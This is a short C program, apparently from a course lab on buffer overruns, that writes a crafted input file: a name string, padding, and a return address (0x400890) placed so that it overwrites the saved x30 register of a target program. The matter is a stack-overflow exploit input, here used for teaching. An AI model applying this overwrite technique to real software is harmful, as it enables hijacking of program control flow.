/*--------------------------------------------------------------------*/
/* createdataB.c                                                      */
/* Author: Vincent Liu, Rashmiya Hasan                                */
/*--------------------------------------------------------------------*/

#include <stdio.h>

int main() {
    FILE* psFile;
    unsigned long targetAddr;
    psFile = fopen("dataB", "w");
    int buffer;

    char name[] = "Vincent and Rashmiya";
    fwrite(&name, sizeof(char), sizeof name, psFile);

    for (buffer = 21; buffer < 48; buffer++) {
        fputc('B', psFile);
    }
    
    targetAddr = 0x400890;
    /*writes the new x30 address into the 48th byte*/
    fwrite(&targetAddr, sizeof(unsigned long), 1, psFile);

    fputc('\n', psFile);
    fclose(psFile);

    return 0;

}